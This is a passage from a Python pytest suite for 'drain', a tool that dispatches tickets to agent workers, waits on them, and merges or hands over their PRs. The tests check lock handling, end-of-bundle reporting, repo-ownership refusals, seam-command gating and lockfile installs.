    r = sb.drain("--once", env={"SPEC_SLICES": "2 3", **machinery(sb, "repo-spec-1")})
    assert r.returncode == 0, r.stderr
    assert "merged" in sb.state(), r.stdout


def test_a_running_drain_holds_its_mark_so_other_merges_wait_on_it(sb):
    sb.write_state({1: {}})
    seen = Path(sb.tmp, "held")
    sb.set_seam(
        'for f in "$HOME"/.cache/drain/alive/*.lock; do '
        f'test -e "$f" && ! flock -n "$f" true && echo held >> {seen}; done; true'
    )
    r = sb.drain()
    assert seen.exists(), r.stdout + r.stderr
    assert read(seen) == "held\n"


def test_a_merged_bundle_gets_an_end_line_with_its_pr_and_sha(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once")
    sha = sb.state()["merged"][0][1]
    ended = sb.ended_lines(r)
    assert len(ended) == 1, r.stdout
    for part in ("#1", "merged", "https://example.test/pull/101", "m" + sha):
        assert part in ended[0]


def test_a_bundle_handed_to_chris_gets_an_end_line_with_the_reason(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"DRAFT_TICKETS": "1"})
    ended = sb.ended_lines(r)
    assert len(ended) == 1, r.stdout
    assert "handed to Chris" in ended[0]
    assert "draft" in ended[0]


def test_a_bundle_cut_short_by_a_stop_gets_a_stopped_end_line(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"HERDR_FLAKY": "99"})
    assert r.returncode == 1
    ended = sb.ended_lines(r)
    assert len(ended) == 1, r.stdout
    assert "stopped" in ended[0]


def test_a_bundle_whose_dispatch_failed_after_the_claim_is_still_announced_before_it_ends(
    sb,
):
    sb.write_state({1: {"title": "first"}, 2: {"title": "second"}})
    r = sb.drain("--once", env={"TAKE": "2", "DISPATCH_FAIL_AFTER_CLAIM": "1"})
    lines = [x for x in r.stdout.splitlines() if x.startswith("bundle ")]
    assert [x.split(":")[0] for x in lines] == ["bundle started", "bundle ended"], (
        r.stdout
    )
    assert "#1 first" in lines[0]
    assert "#2 second" in lines[0]


def test_a_refused_dispatch_announces_no_bundle(sb):
    sb.write_state({1: {}})
    r = sb.drain(env={"DISPATCH_REFUSE": "1"})
    assert "bundle started:" not in r.stdout
    assert "bundle ended:" not in r.stdout


def test_a_worker_still_working_is_waited_for_until_it_goes_idle(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"HERDR_WORKING_POLLS": "4"})
    assert r.returncode == 0, r.stderr
    assert [m[0] for m in sb.state()["merged"]] == [[1]]
    gets = [c for c in sb.herdr_calls() if c[:2] == ["agent", "get"]]
    assert len(gets) >= 5


def test_an_idle_worker_with_no_pr_is_a_failed_build_not_a_wait_forever(sb):
    sb.write_state({1: {}})
    sb.drain("--once", env={"FAIL_TICKETS": "1"})
    assert "is idle with no PR" in sb.handed_comment(1)[0]


def test_a_worker_that_is_gone_with_no_pr_is_a_failed_build(sb):
    sb.write_state({1: {}})
    sb.drain("--once", env={"FAIL_TICKETS": "1", "HERDR_GONE": "1"})
    assert "the worker repo-1 is gone" in sb.handed_comment(1)[0]
    assert not any(c[:2] == ["agent", "prompt"] for c in sb.herdr_calls()), (
        "nothing to prompt"
    )


def test_a_herdr_that_cannot_be_asked_stops_the_drain(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"HERDR_DOWN": "1"})
    assert r.returncode == 1
    assert "stopped: herdr agent get repo-1:" in r.stdout
    assert "ready-for-human" not in sb.labels(1)


def test_a_herdr_that_hangs_stops_the_drain_naming_herdr(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"HERDR_HANG": "1", "DRAIN_HERDR_SECONDS": "0.5"})
    assert r.returncode == 1, (r.stdout, r.stderr)
    assert "stopped: herdr agent get repo-1: timed out after 0.5s" in r.stdout
    assert "ready-for-human" not in sb.labels(1)


def test_a_light_tier_worker_that_landed_on_main_with_no_pr_is_a_merge(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"LIGHT": "1"})
    assert r.returncode == 0, r.stderr
    assert "#1  (landed on main, no PR)" in r.stdout
    assert "implement-1" in read(sb.cleanup_log)


def test_a_rerun_with_a_gone_worker_and_no_pr_hands_the_ticket_over(sb):
    sb.write_state(
        {1: {"labels": ["in-progress"]}, 2: {}},
        comments=[["1", "drain anchor: implement-1"]],
    )
    sb.drain("--once", env={"HERDR_GONE": "1"})
    assert sb.dispatch_runs() == [], (
        "a resumed ticket is waited on, never dispatched twice"
    )
    assert "ready-for-human" in sb.labels(1)


def test_a_merged_ticket_the_open_list_still_carries_is_not_resumed(sb):
    sb.write_state({1: {}})
    r = sb.drain("--max", "3", env={"STALE_LISTING": "1"})
    assert r.returncode == 0, r.stderr
    assert len(sb.dispatch_runs()) == 1
    assert [m[0] for m in sb.state()["merged"]] == [[1]]
    assert len(sb.ended_lines(r)) == 1, r.stdout
    assert "landed on main, no PR" not in r.stdout


def test_a_closed_ticket_the_open_list_carries_is_not_resumed_by_a_fresh_run(sb):
    sb.write_state(
        {1: {"state": "closed", "labels": ["in-progress"]}, 2: {}},
        comments=[["1", "drain anchor: implement-1"]],
    )
    r = sb.drain("--once", env={"STALE_LISTING": "1"})
    assert r.returncode == 0, r.stderr
    assert [c["n"] for c in sb.dispatch_runs()] == ["2"], r.stdout
    assert [m[0] for m in sb.state()["merged"]] == [[2]]


def test_an_open_ticket_the_list_carries_after_losing_in_progress_is_not_resumed(sb):
    sb.write_state(
        {1: {"labels": []}, 2: {}}, comments=[["1", "drain anchor: implement-1"]]
    )
    r = sb.drain("--once", env={"STALE_LABELS": "1"})
    assert r.returncode == 0, r.stderr
    assert [c["n"] for c in sb.dispatch_runs()] == ["2"], r.stdout


def test_an_anchor_this_run_ended_is_not_resumed_even_when_its_reread_is_stale(sb):
    sb.write_state({1: {}})
    r = sb.drain("--max", "3", env={"STALE_LISTING": "1", "STALE_VIEW": "1"})
    assert r.returncode == 0, r.stderr
    assert len(sb.ended_lines(r)) == 1, r.stdout
    assert "landed on main, no PR" not in r.stdout


def test_a_rerun_checks_an_open_pr_without_rebuilding(sb):
    sb.write_state(
        {1: {"labels": ["in-progress"]}}, comments=[["1", "drain anchor: implement-1"]]
    )
    wt = sb.worktree(1)
    sb.git(sb.repo, "worktree", "add", "-q", "-b", "implement-1", wt, "origin/main")
    write(Path(wt, "w.txt"), "w\n")
    sb.git(wt, "add", ".")
    sb.git(wt, "commit", "-qm", "worker commit")
    sb.git(wt, "push", "-q", "origin", "HEAD:implement-1")
    st = sb.state()
    st["prs"]["implement-1"] = {
        "number": 101,
        "url": "https://example.test/pull/101",
        "closes": [1],
        "head": sb.git(wt, "rev-parse", "HEAD"),
        "draft": False,
        "status": "CLEAN",
        "body": "Door: two-way: nothing",
    }
    sb.save(st)
    r = sb.drain("--once")
    assert r.returncode == 0, r.stderr
    assert sb.dispatch_runs() == []
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


def test_a_live_workers_ticket_is_not_adopted(sb):
    # In-progress with a worktree, but no drain anchor comment: a worker
    # `implement-dispatch` started. drain leaves it and takes ticket 2.
    sb.write_state({1: {"labels": ["in-progress"]}, 2: {}})
    sb.git(
        sb.repo,
        "worktree",
        "add",
        "-q",
        "-b",
        "implement-1",
        sb.worktree(1),
        "origin/main",
    )
    sb.drain("--once")
    assert [c["n"] for c in sb.dispatch_runs()] == ["2"]
    assert sb.labels(1) == ["in-progress"]


def test_a_ticket_drain_handed_to_chris_is_not_adopted_when_it_is_readied_again(sb):
    sb.write_state(
        {1: {"labels": ["in-progress"]}},
        comments=[
            ["1", "drain anchor: implement-1"],
            ["1", "drain could not land this ticket (x)"],
        ],
    )
    sb.git(
        sb.repo,
        "worktree",
        "add",
        "-q",
        "-b",
        "implement-1",
        sb.worktree(1),
        "origin/main",
    )
    sb.drain("--once")
    assert sb.dispatch_runs() == []
    assert sb.labels(1) == ["in-progress"]


def test_a_failed_claim_comment_leaves_the_ticket_ready(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"FAIL_VERB": "comment"})
    assert sb.labels(1) == ["ready-for-agent"]
    assert "stopped:" in r.stdout


def test_a_pr_closing_a_ticket_the_bundle_comment_does_not_name_is_a_failed_build(sb):
    sb.write_state({1: {}, 2: {}})
    sb.drain("--once", env={"EXTRA_CLOSE": "2"})
    assert "merged" not in sb.state()
    assert "which no drain bundle: comment on #1 names" in sb.handed_comment(1)[0]
    assert "ready-for-human" in sb.labels(1)
    assert "ready-for-human" not in sb.labels(2), "drain never claimed it (#2301)"


def test_a_ticket_another_worker_holds_is_not_touched_by_a_merge(sb):
    sb.write_state({1: {}, 2: {}, 3: {"labels": ["in-progress"], "assignees": ["me"]}})
    sb.drain("--once", env={"TAKE": "2"})
    assert sb.state()["merged"][0][0] == [1, 2]
    assert sb.labels(3) == ["in-progress"]
    assert sb.state()["issues"]["3"]["assignees"] == ["me"]


def test_the_lock_and_agent_names_match_implement_dispatch(sb, tmp_path, monkeypatch):
    # drain cannot import the Rust it mirrors; this pins what it copies.
    source = read(
        str(Path(HERE, "..", "flow", "lane", "src", "bin", "implement_dispatch.rs"))
    )
    sys.path.insert(0, HERE)
    import drain

    # The lock drain takes is the path implement_dispatch.rs formats, not a
    # name only the test knows: run drain's own lock under a scratch HOME and
    # compare the file it creates with the Rust format string.
    assert "{}/.implement-dispatch-claim-{}.lock" in source
    assert "slug.replace('/', \"__\")" in source
    import types

    home = tmp_path / "lock-home"
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    with drain.claim_lock(types.SimpleNamespace(repo="owner/name")):
        pass
    assert Path(home, ".implement-dispatch-claim-owner__name.lock").exists()
    # The worker's herdr agent name drain looks for is the one the Rust formats.
    assert "32usize.saturating_sub(suffix.len())" in source
    assert 'Mode::Plain => format!("-{n}")' in source
    # ...and drain's own cut, called on a checkout name past 32 characters.
    long_root = "r" * 40
    ctx = types.SimpleNamespace(root=str(Path("/x", long_root)))
    name = drain.agent_name(ctx, 7, drain.TICKET)
    assert name == long_root[: 32 - len("-7")] + "-7" and len(name) == 32


def test_refuses_a_repo_the_user_does_not_own(sb):
    sb.write_state({1: {}})
    sb.set_origin("someone-else/repo")
    r = sb.drain("--once")
    assert r.returncode != 0
    assert sb.dispatch_runs() == []
    assert "someone-else" in r.stderr


def test_runs_on_a_repo_whose_owner_is_on_the_owned_list(sb):
    """`chinstrap45` is not the login `me`, but it is on `common/owned-owners.txt` (#2005)."""
    sb.set_origin("ChinStrap45/repo")
    r = sb.drain("--once")
    assert "not owned" not in r.stderr, r.stderr
    assert r.returncode == 0 and "queue empty" in r.stdout, (r.stdout, r.stderr)


def test_the_login_owns_its_repo_whatever_the_case_of_the_origin(sb):
    sb.set_origin("ME/repo")
    r = sb.drain("--once")
    assert "not owned" not in r.stderr, r.stderr
    assert r.returncode == 0, (r.stdout, r.stderr)


def test_refuses_any_repo_when_the_owned_list_cannot_be_read(sb):
    """A lost `common/owned-owners.txt` refuses even the login's own repo (#2005)."""
    sb.write_state({1: {}})
    missing = str(Path(sb.tmp, "missing-list"))
    code = (
        "import runpy, sys\n"
        f"sys.path.insert(0, {str(Path(HERE, os.pardir, 'common'))!r})\n"
        f"import owners; owners.OWNERS_FILE = {missing!r}\n"
        f"sys.argv = [{DRAIN!r}, '--repo', {sb.repo!r}, '--once']\n"
        f"runpy.run_path({DRAIN!r}, run_name='__main__')\n"
    )
    r = subprocess.run(
        [sys.executable, "-c", code], capture_output=True, text=True, env=sb.drain_env()
    )
    assert r.returncode == 1, (r.stdout, r.stderr)
    assert sb.dispatch_runs() == []
    assert (
        "owned-owners list" in r.stderr
        and "missing-list" in r.stderr
        and "Traceback" not in r.stderr
    ), r.stderr


def test_each_merge_runs_the_per_change_command_and_no_run_follows_the_last_bundle(sb):
    sb.write_state({1: {}, 2: {}})
    sb.set_seam('echo run >> "$SEAM_LOG"')
    r = sb.drain(
        "--max", "2"
    )  # main never moves past either PR: the merge still runs it
    assert [m[0] for m in sb.state()["merged"]] == [[1], [2]], r.stdout
    assert sb.seam_runs() == ["run", "run"], r.stdout
    logs = [p.name for p in Path(sb.tmp, "logs").iterdir()]
    assert not [x for x in logs if x.startswith(("last-green-", "full-suite-"))], logs


def test_a_declared_narrowed_command_is_listed_then_run_in_place_of_the_seam(sb):
    sb.write_state({1: {}})
    noting(sb)
    sb.set_seam('echo seam >> "$SEAM_LOG"', narrowed="sh note.sh narrowed")
    r = sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["narrowed --list", "narrowed"]


# No redirection in the line itself: only `&&` makes it more than one command.
CHAINED = "sh note.sh first && sh note.sh second"


def noting(sb):
    """A `note.sh` on main that logs its arguments to `$SEAM_LOG`."""
    write(Path(sb.repo, "note.sh"), 'echo "$*" >> "$SEAM_LOG"\n')


def test_a_chained_narrowed_command_is_run_once_and_never_to_list(sb):
    # #2240: `--list` appended to a chain reaches its last command only.
    sb.write_state({1: {}})
    noting(sb)
    sb.set_seam("false", narrowed=CHAINED)
    r = sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["first", "second"]
    (comment,) = pr_comments(sb)
    assert comment.startswith("selector: not checked: "), comment
    assert "is not one plain command" in comment


def test_a_chained_narrowed_command_is_listed_by_its_listing_line(sb):
    sb.write_state({1: {}})
    noting(sb)
    sb.set_seam("false", narrowed=CHAINED, listing="echo alpha/a.test.sh")
    r = sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["first", "second"]
    assert pr_comments(sb) == [
        "selector: listed 1 suite from `echo alpha/a.test.sh`\n\n```\nalpha/a.test.sh\n```"
    ]


def test_a_repo_that_declares_no_per_change_command_merges_nothing_and_says_why(sb):
    sb.write_state({1: {}})
    write(Path(sb.repo, "AGENTS.md"), "# Agents\n\nNo seam here.\n")
    sb.git(sb.repo, "add", ".")
    sb.git(sb.repo, "commit", "-qm", "no seam")
    sb.git(sb.repo, "push", "-q", "origin", "main")
    sb.drain("--once")
    assert "merged" not in sb.state()
    assert "AGENTS.md has no `## End-to-end seam` section" in sb.handed_comment(1)[0]


def test_a_pr_that_edits_its_own_seam_section_is_gated_by_mains(sb):
    # C8: the command is read from the base, so a PR cannot choose its own gate.
    sb.write_state({1: {}})
    sb.set_seam('echo base >> "$SEAM_LOG"')
    pr_agents = '## End-to-end seam\n\n- **Seam**: `echo pr >> "$SEAM_LOG"`\n- **Blind to**: the live editor\n'
    r = sb.drain("--once", env={"PR_AGENTS": pr_agents})
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["base"]


def test_land_testcmd_is_not_what_a_merge_runs(sb):
    sb.write_state({1: {}})
    sb.git(
        sb.repo, "config", "land.testcmd", "false"
    )  # the fixture's AGENTS.md declares `true`
    sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


def test_a_lockfile_gets_its_dependencies_installed_before_the_seam_runs(sb):
    sb.write_state({1: {}})
    sb.lockfile_repo()
    r = sb.drain("--once", env={"RESET_TO_OLD": "1"})
    assert sb.seam_runs() == ["npm ci", "seam"], r.stdout
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


def test_a_nested_lockfile_gets_its_dependencies_installed_in_its_own_directory(sb):
    sb.write_state({1: {}})
    sb.lockfile_repo(where="test-audit")
    r = sb.drain("--once", env={"RESET_TO_OLD": "1"})
    assert sb.seam_runs() == ["npm ci", "seam"], r.stdout
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


def test_every_tracked_lockfile_gets_its_own_install(sb):
    sb.write_state({1: {}})
    sb.lockfile_repo(where="test-audit")
    write(Path(sb.repo, "package-lock.json"), "{}\n")
    sb.git(sb.repo, "add", ".")
    sb.git(sb.repo, "commit", "-qm", "root lockfile")
    sb.git(sb.repo, "push", "-q", "origin", "main")
    sb.set_seam(
        'test -d node_modules && test -d test-audit/node_modules && echo seam >> "$SEAM_LOG"'
    )
    r = sb.drain("--once", env={"RESET_TO_OLD": "1"})
    assert sb.seam_runs() == ["npm ci", "npm ci", "seam"], r.stdout


def test_a_repo_without_a_lockfile_installs_nothing(sb):
    sb.write_state({1: {}})
    sb.lockfile_repo(lock=False)
    sb.set_seam('echo seam >> "$SEAM_LOG"')
    sb.drain("--once", env={"RESET_TO_OLD": "1"})
    assert sb.seam_runs() == ["seam"]


def test_a_failed_install_is_a_failed_build_and_the_seam_never_runs(sb):
    sb.write_state({1: {}})
    sb.lockfile_repo()
    sb.set_seam('echo seam >> "$SEAM_LOG"')  # logs even without node_modules
    sb.drain("--once", env={"RESET_TO_OLD": "1", "NPM_RED": "1"})
    assert "merged" not in sb.state()
    assert "`npm ci` failed" in sb.handed_comment(1)[0]
    runs = sb.seam_runs()  # a ticket gets two tries
    assert runs and set(runs) == {"npm ci"}, runs


def test_an_npm_that_cannot_start_is_a_failed_build_not_a_crash(sb):
    sb.write_state({1: {}})
    sb.lockfile_repo()
    Path(sb.bin, "npm").unlink()
    sb.drain(
        "--once",
        env={
            "RESET_TO_OLD": "1",
            "PATH": sb.bin + os.pathsep + "/usr/bin" + os.pathsep + "/bin",
        },
    )
    assert "merged" not in sb.state()
    assert "`npm ci` could not start" in sb.handed_comment(1)[0]


def gate_repo(sb, listed, declared=True):
    """Commit to main a `tests/all.sh` stub and an `AGENTS.md` declaring it as
    the `Seam`, with the narrowed `--changed origin/main` form as `Narrowed`
    when `declared`. With `--list` the stub prints `listed` and logs its
    arguments to `$SEAM_LOG`; otherwise it fails the suite `SEAM_RED` names."""
    Path(sb.repo, "tests").mkdir(parents=True, exist_ok=True)
    write(
        str(Path(sb.repo, "tests", "all.sh")),
        '#!/bin/sh\ncase " $* " in *" --list "*) echo "$*" >> "$SEAM_LOG"; printf "%s\\n" '
        + " ".join(listed)
        + "; exit 0;; esac\n"
        'test -z "$SEAM_RED" && exit 0\necho "FAIL $SEAM_RED"; exit 1\n',
        0o755,
    )
    sb.set_seam(
        "bash tests/all.sh",
        narrowed="bash tests/all.sh --changed origin/main" if declared else None,
    )


def test_no_merge_means_no_run(sb):
    sb.write_state({})
    sb.set_seam('echo run >> "$SEAM_LOG"')
    sb.drain()
    assert sb.seam_runs() == []


def test_anchor_starts_the_bundle_from_that_ticket_and_only_the_first(sb):
    sb.write_state({1: {}, 2: {}, 3: {}})
    r = sb.drain("--anchor", "3", "--max", "2")
    assert r.returncode == 0, r.stderr
    assert [c["n"] for c in sb.dispatch_runs()] == ["3", "1"]
    assert [c["tickets"] for c in sb.dispatch_runs()] == [["3"], ["1"]]


def test_anchor_that_is_not_ready_or_is_blocked_is_refused_before_any_work(sb):
    sb.write_state(
        {1: {}, 2: {"labels": ["in-progress"]}, 3: {"body": "## Blocked by\n\n- #1\n"}}
    )
    for n in ("2", "3", "9"):
        r = sb.drain("--anchor", n)
        assert r.returncode == 1, n
        assert f"--anchor #{n} is not an open, ready, unblocked ticket" in r.stdout
    assert sb.dispatch_runs() == []
    assert sb.labels(1) == ["ready-for-agent"]


def test_a_ready_slice_is_never_the_anchor_and_never_joins_a_bundle(sb):
    # A slice is built inside its spec run only, even one older than every
    # lone ticket and one the chooser asks for.
    spec = {"labels": ["spec"], "body": "the spec"}
    sb.write_state({1: {"parent": 9}, 2: {}, 3: {"parent": 9}, 4: {}, 9: spec})
    r = sb.drain("--once", env={"TAKE": "3"})
    assert r.returncode == 0, r.stderr
    assert [c["tickets"] for c in sb.dispatch_runs()] == [["2"]]
    prompt = sb.chooser_runs()[0]["prompt"]
    assert "#2 is the anchor" in prompt
    assert "- #4 ticket 4" in prompt
    assert "#1 " not in prompt
    assert "#3 " not in prompt
    assert sb.labels(1) == ["ready-for-agent"]
    assert sb.labels(3) == ["ready-for-agent"]
    r = sb.drain("--anchor", "3")
    assert r.returncode == 1
    assert "--anchor #3 is not an open, ready, unblocked ticket" in r.stdout


def test_a_failed_check_prompts_the_worker_with_the_reason_and_waits_for_it_to_start_working(
    sb,
):
    sb.write_state({1: {}})
    sb.drain("--once", env={"DRAFT_TICKETS": "1"})
    prompts = [c for c in sb.herdr_calls() if c[:2] == ["agent", "prompt"]]
    assert len(prompts) == 1
    assert "the PR is up but drain's check of it failed" in prompts[0][3]
    assert "still a draft" in prompts[0][3]
    assert prompts[0][4:7] == ["--wait", "--until", "working"]


def test_a_blocked_worker_with_no_pr_is_handed_over_and_never_prompted_2303(sb):
    sb.write_state({1: {}})
    sb.drain("--once", env={"FAIL_TICKETS": "1", "HERDR_STATUS": "blocked"})
    assert [c for c in sb.herdr_calls() if c[:2] == ["agent", "prompt"]] == []
    assert "is blocked with no PR" in sb.handed_comment(1)[0]
    assert "ready-for-human" in sb.labels(1)


def test_a_plain_worker_idle_with_no_pr_is_resumed_once_then_handed_over_2151(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"FAIL_TICKETS": "1"})
    prompts = [c for c in sb.herdr_calls() if c[:2] == ["agent", "prompt"]]
    assert len(prompts) == 1, "the resume is the one prompt: no nudge after it"
    assert "§ Review" in prompts[0][3]
    assert "resumed: repo-1 was idle with no PR" in r.stdout
    assert "drain's one resume prompt did not help" in sb.handed_comment(1)[0]
    assert "ready-for-human" in sb.labels(1)


def test_a_plain_worker_that_puts_its_pr_up_after_the_resume_is_merged_2151(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"PR_ON_PROMPT": "1"})
    assert r.returncode == 0, r.stderr
    assert "resumed: repo-1 was idle with no PR" in r.stdout
    assert [m[0] for m in sb.state()["merged"]] == [[1]]
    assert "ready-for-human" not in sb.labels(1)


def test_a_blocked_worker_is_a_failed_build_not_a_wait_for_the_wall_clock(sb):
    sb.write_state({1: {}})
    sb.drain("--once", env={"FAIL_TICKETS": "1", "HERDR_STATUS": "blocked"})
    assert "is blocked with no PR" in sb.handed_comment(1)[0]


def test_a_bundle_handed_to_chris_closes_its_workers_pane(sb):
    sb.write_state({1: {}})
    sb.drain("--once", env={"FAIL_TICKETS": "1"})
    assert ["pane", "close", "w9:p1"] in sb.herdr_calls()


def test_a_ticket_whose_workspace_is_kept_is_not_picked_and_an_anchor_naming_it_is_refused(
    sb,
):
    sb.write_state({1: {}, 2: {}})
    sb.git(
        sb.repo,
        "worktree",
        "add",
        "-q",
        "-b",
        "implement-1",
        sb.worktree(1),
        "origin/main",
    )
    r = sb.drain("--anchor", "1")
    assert r.returncode == 1
    assert (
        "--anchor #1 is not an open, ready, unblocked ticket without a kept workspace"
        in r.stdout
    )
    assert sb.dispatch_runs() == []
    sb.drain("--once")
    assert [c["n"] for c in sb.dispatch_runs()] == ["2"]


def test_a_transient_look_failure_does_not_fail_the_build(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"HERDR_FLAKY": "2"})
    assert r.returncode == 0, r.stdout
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


def test_a_dispatch_that_fails_after_the_claim_is_this_bundles_failed_build(sb):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain("--once", env={"DISPATCH_FAIL_AFTER_CLAIM": "1", "HERDR_GONE": "1"})
    assert "stopped" not in r.stdout
    assert len(sb.dispatch_runs()) == 1, (
        "a failure after the claim is not retried by dispatching again"
    )
    assert "ready-for-human" in sb.labels(1)
    assert sb.handed_comment(1)[0].count("Last failure") == 1


def test_a_drain_run_from_a_linked_worktree_names_the_primary_checkout(sb):
    sb.write_state({1: {}})
    linked = str(Path(sb.tmp, "linked"))
    sb.git(sb.repo, "worktree", "add", "-q", "--detach", linked, "origin/main")
    r = sb.drain("--once", "--repo", linked)
    assert r.returncode == 0, r.stdout + r.stderr
    assert sb.dispatch_runs()[0]["argv"][:2] == ["--repo", sb.repo]
    assert ["agent", "get", "repo-1"] in sb.herdr_calls()


def test_an_empty_queue_says_so(sb):
    r = sb.drain()
    assert r.returncode == 0, r.stderr
    assert r.stdout.splitlines()[0] == "nothing to drain"
    assert "ended: queue empty" in r.stdout
    assert sb.dispatch_runs() == []


def test_a_ticket_closed_by_hand_is_moot_with_no_sha_and_never_landed(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"LIGHT": "1", "MOOT": "1"})
    assert r.returncode == 0, r.stderr
    assert "closed, no PR:\n  #1  moot (closed, no PR)\n" in r.stdout
    assert "landed" not in r.stdout
    assert "merged:" not in r.stdout
    assert "nothing to drain" not in r.stdout
    assert "implement-1" in read(sb.cleanup_log)


def test_a_landed_ticket_is_recorded_with_the_commit_that_closed_it_not_mains_tip(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"LIGHT": "1", "LATER": "1"})
    assert r.returncode == 0, r.stderr
    closing = sb.state()["issues"]["1"]["closed_by"]
    tip = sb.git(sb.origin, "rev-parse", "main")
    assert closing != tip
    assert f"  #1  (landed on main, no PR)  {closing}\n" in r.stdout + "\n"
    assert tip not in r.stdout


def test_a_bundle_of_one_landed_and_one_moot_ticket_records_each_as_what_it_was(sb):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain("--once", env={"LIGHT": "1", "MOOT": "2", "TAKE": "2"})
    assert r.returncode == 0, r.stderr
    closing = sb.state()["issues"]["1"]["closed_by"]
    assert f"merged:\n  #1  (landed on main, no PR)  {closing}" in r.stdout
    assert "closed, no PR:\n  #2  moot (closed, no PR)" in r.stdout


def test_a_close_whose_cause_cannot_be_read_is_not_called_landed_or_moot(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"LIGHT": "1", "FAIL_EVENTS": "1"})
    assert r.returncode == 0, r.stderr
    assert "landing not verified" in r.stdout
    assert "(landed on main" not in r.stdout
    assert "moot" not in r.stdout


def test_an_empty_first_listing_is_read_again_before_drain_gives_up(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"LAG_LISTING": "1"})
    assert r.returncode == 0, r.stderr
    assert "nothing to drain" not in r.stdout
    assert [m[0] for m in sb.state()["merged"]] == [[1]]


def test_a_listing_that_stays_empty_is_read_once_more_and_not_again(sb):
    sb.write_state({})
    r = sb.drain()
    assert "nothing to drain" in r.stdout
    assert sb.state()["ready_reads"] == 2


def test_a_run_that_empties_the_queue_says_so_and_still_exits_zero(sb):
    sb.write_state({1: {}})
    r = sb.drain()
    assert r.returncode == 0, r.stderr
    assert "merged:" in r.stdout
    assert r.stdout.splitlines()[-1] == "ended: queue empty"
    assert not any(x.startswith("stopped:") for x in r.stdout.splitlines())


def test_a_run_that_reaches_once_names_the_limit_and_the_tickets_left(sb):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain("--once")
    assert "ended: --once reached" in r.stdout
    assert "passed over: #2 ready, not started (--once reached)" in r.stdout


def test_a_run_that_reaches_max_names_the_limit_and_the_tickets_left(sb):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain("--max", "1")
    assert "ended: --max 1 reached" in r.stdout
    assert "passed over: #2 ready, not started (--max 1 reached)" in r.stdout


def test_every_ready_ticket_drain_passed_over_is_named_with_its_reason(sb):
    sb.write_state(
        {
            1: {"body": "## Blocked by\n\n- #2\n"},
            2: {"labels": ["ready-for-agent", "in-progress"]},
            3: {"labels": ["ready-for-agent", "ready-for-human"]},
            4: {"labels": ["ready-for-agent", "needs-info"]},
        }
    )
    r = sb.drain()
    assert r.returncode == 0, r.stderr
    lines = r.stdout.splitlines()
    assert "passed over: #1 blocked by #2" in lines
    assert "passed over: #2 claimed (in-progress)" in lines
    assert "passed over: #3 ready-for-human" in lines
    assert "passed over: #4 label needs-info" in lines
    assert lines[-1] == "ended: queue empty"
    assert sb.dispatch_runs() == []


def test_a_ready_ticket_with_a_kept_workspace_is_named_as_passed_over(sb):
    sb.write_state({1: {}})
    Path(sb.worktree(1)).mkdir(parents=True)
    r = sb.drain()
    assert "passed over: #1 workspace kept" in r.stdout


def test_a_run_that_stops_ends_with_a_line_saying_it_stopped(sb):
    sb.write_state({1: {}, 2: {}, 3: {}})
    r = sb.drain(env={"FAIL_TICKETS": "1 2"})
    assert r.returncode == 1
    assert "stopped: 2 bundles in a row" in r.stdout
    assert r.stdout.splitlines()[-1] == "ended: stopped"


def test_a_ticket_closed_by_hand_whose_commit_on_main_says_closes_is_landed_not_moot(
    sb,
):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"LIGHT": "1", "HAND": "1"})
    assert r.returncode == 0, r.stderr
    tip = sb.git(sb.origin, "rev-parse", "main")
    assert f"merged:\n  #1  (landed on main, no PR)  {tip}" in r.stdout
    assert "moot" not in r.stdout


def test_a_closing_commit_that_is_not_on_main_is_not_called_landed(sb):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"LIGHT": "1", "OFF_MAIN": "1"})
    assert r.returncode == 0, r.stderr
    assert "landing not verified: closing commit" in r.stdout
    assert "is not on origin/main" in r.stdout
    assert "(landed on main" not in r.stdout


def test_a_closing_commit_git_cannot_find_says_it_could_not_be_checked_not_that_it_is_off_main(
    sb,
):
    sb.write_state({1: {}})
    r = sb.drain("--once", env={"LIGHT": "1", "BOGUS": "1"})
    assert r.returncode == 0, r.stderr
    assert "landing not verified: could not check closing commit" in r.stdout
    assert "is not on origin/main" not in r.stdout


def test_a_ticket_claimed_by_an_assignee_alone_is_not_said_to_carry_in_progress(sb):
    sb.write_state({1: {"assignees": ["me"]}})
    r = sb.drain()
    assert "passed over: #1 claimed (assigned)" in r.stdout.splitlines()
    assert "in-progress" not in r.stdout


def test_a_spec_drain_cannot_start_is_named_when_the_run_ends_on_a_limit(sb):
    sb.write_state({1: {}, 9: {"labels": ["spec"]}, 10: {"parent": 9}})
    r = sb.drain("--once")
    assert "ended: --once reached" in r.stdout
    assert "waiting: ready slices of spec #9, which drain cannot start" in r.stdout


def test_a_limit_exit_lists_what_is_ready_now_not_what_was_ready_at_the_last_read(sb):
    sb.write_state({1: {}, 2: {}})
